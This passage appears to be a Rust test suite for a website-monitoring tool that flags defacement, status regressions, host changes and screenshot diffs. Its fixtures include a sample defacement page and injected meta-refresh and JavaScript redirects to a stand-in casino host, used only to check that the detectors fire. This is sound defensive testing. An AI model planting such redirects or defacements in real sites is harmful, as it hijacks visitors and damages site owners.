            |body: &str| format!("<html><head><title>t</title></head><body>{body}</body></html>");
        let rich: String = (0..10)
            .map(|i| {
                format!("<section><h2>{i}</h2><p>text</p><ul><li>a</li><li>b</li></ul></section>")
            })
            .collect();
        let edited = rich.replacen("<p>text</p>", "<p>edited <b>text</b></p>", 1);
        let defaced = "<center><h1>owned</h1><marquee>x</marquee></center>";
        assert!(run(&DomStructureShift, &page(&rich), &page(&edited)).is_none());
        let hit = run(&DomStructureShift, &page(&rich), &page(defaced)).unwrap();
        assert!(
            hit.message.starts_with("Page structure changed by"),
            "{}",
            hit.message
        );
        assert!(hit.details["distance"].as_f64().unwrap() >= 0.5);
        // Tiny pages and non-HTML are skipped.
        assert!(run(&DomStructureShift, "<p>a</p>", "<div><span>b</span></div>").is_none());
        let json = Document::new("{}", Some("application/json"), &HtmlLimits::default());
        let meta = Meta::default();
        assert!(
            DomStructureShift
                .check(&json, &json, &meta, &Config::default())
                .is_none()
        );
    }

    #[test]
    fn tag_distance_bounds() {
        assert_eq!(tag_distance(&[], &[]), 0.0);
        assert_eq!(tag_distance(&["a", "b"], &["a", "b"]), 0.0);
        assert_eq!(tag_distance(&["a", "b"], &["c", "d"]), 1.0);
        let d = tag_distance(&["a", "b", "c", "d"], &["a", "b", "c", "x"]);
        assert!(d > 0.0 && d < 0.5, "{d}");
    }

    #[test]
    fn meta_refresh_external() {
        let refresh = |c: &str| format!("<meta http-equiv='Refresh' content=\"{c}\">");
        let hit = run(
            &MetaRefreshExternal,
            "",
            &refresh("0; URL='https://casino.example/?x=1'"),
        )
        .unwrap();
        assert!(hit.message.contains("casino.example"), "{}", hit.message);
        assert!(run(&MetaRefreshExternal, "", &refresh("5;url=/new-home")).is_none());
        assert!(
            run(
                &MetaRefreshExternal,
                "",
                &refresh("0; url=https://example.com/")
            )
            .is_none()
        );
        assert!(run(&MetaRefreshExternal, "", &refresh("30")).is_none());
        let old = refresh("0; url=https://partner.example/");
        assert!(run(&MetaRefreshExternal, &old, &old).is_none());
        assert_eq!(
            refresh_target("0,url=\"https://a.example\""),
            Some("https://a.example".into())
        );
        // Non-ASCII characters straddling byte 4 must not panic on slicing.
        assert_eq!(
            refresh_target("0; a\u{1f389}https://a.example"),
            Some("a\u{1f389}https://a.example".into())
        );
    }

    #[test]
    fn js_redirect_external() {
        let script = |code: &str| format!("<script>{code}</script>");
        for code in [
            "window.location='https://casino.example/'",
            "location.href = \"https://casino.example/\";",
            "document.location.replace(`https://casino.example/`)",
            "if(x){top.location.assign('//casino.example/a')}",
        ] {
            assert!(
                run(&JsRedirectExternal, "", &script(code)).is_some(),
                "{code}"
            );
        }
        for code in [
            "location.href = '/login'",
            "if (location == 'https://casino.example/') {}",
            "location.href = url",
            "window.location = 'https://news.example.com/'",
        ] {
            assert!(
                run(&JsRedirectExternal, "", &script(code)).is_none(),
                "{code}"
            );
        }
        let old = script("location='https://partner.example/'");
        assert!(run(&JsRedirectExternal, &old, &old).is_none());
        assert_eq!(
            js_redirects("location=\"unterminated"),
            Vec::<String>::new()
        );
    }

    #[test]
    fn status_regressed_and_final_host() {
        let run_meta = |rule: &dyn Rule, meta: Meta<'_>| {
            rule.check(
                &Document::empty(),
                &Document::empty(),
                &meta,
                &Config::default(),
            )
        };
        let status = |before, after| Meta {
            before_status: Some(before),
            status: Some(after),
            ..Meta::default()
        };
        assert!(run_meta(&StatusRegressed, status(200, 404)).is_some());
        assert!(run_meta(&StatusRegressed, status(204, 503)).is_some());
        assert!(run_meta(&StatusRegressed, status(200, 200)).is_none());
        assert!(run_meta(&StatusRegressed, status(404, 500)).is_none());
        assert!(run_meta(&StatusRegressed, Meta::default()).is_none());

        let a = Url::parse("https://www.example.com/").unwrap();
        let b = Url::parse("https://example.com/home").unwrap();
        let c = Url::parse("https://casino.example/").unwrap();
        let hosts = |before, after| Meta {
            before_url: Some(before),
            url: Some(after),
            ..Meta::default()
        };
        assert!(run_meta(&FinalHostChanged, hosts(&a, &b)).is_none());
        assert!(run_meta(&FinalHostChanged, hosts(&b, &a)).is_none());
        let hit = run_meta(&FinalHostChanged, hosts(&a, &c)).unwrap();
        assert_eq!(hit.details["after"], "casino.example");
        let edited = Meta {
            watch_url: Some(&c),
            ..hosts(&a, &c)
        };
        assert!(run_meta(&FinalHostChanged, edited).is_none());
    }

    #[test]
    fn visual_change_fires_above_threshold_only() {
        let run_meta = |meta: Meta<'_>| {
            VisualChange.check(
                &Document::empty(),
                &Document::empty(),
                &meta,
                &Config::default(),
            )
        };
        // No screenshot diff -> quiet.
        assert!(run_meta(Meta::default()).is_none());
        // Below threshold -> quiet.
        assert!(
            run_meta(Meta {
                visual_change_pct: Some(0.5),
                visual_threshold_pct: 1.0,
                ..Meta::default()
            })
            .is_none()
        );
        // Zero change even with 0% threshold -> quiet.
        assert!(
            run_meta(Meta {
                visual_change_pct: Some(0.0),
                visual_threshold_pct: 0.0,
                ..Meta::default()
            })
            .is_none()
        );
        // Above threshold -> fires with percentage metadata.
        let hit = run_meta(Meta {
            visual_change_pct: Some(12.345),
            visual_threshold_pct: 1.0,
            ..Meta::default()
        })
        .unwrap();
        assert_eq!(
            hit.message,
            "Screenshot changed by 12.35% (threshold 1.00%)"
        );
        assert_eq!(hit.details["change_pct"], 12.35);
        assert_eq!(hit.details["threshold_pct"], 1.0);
    }
}
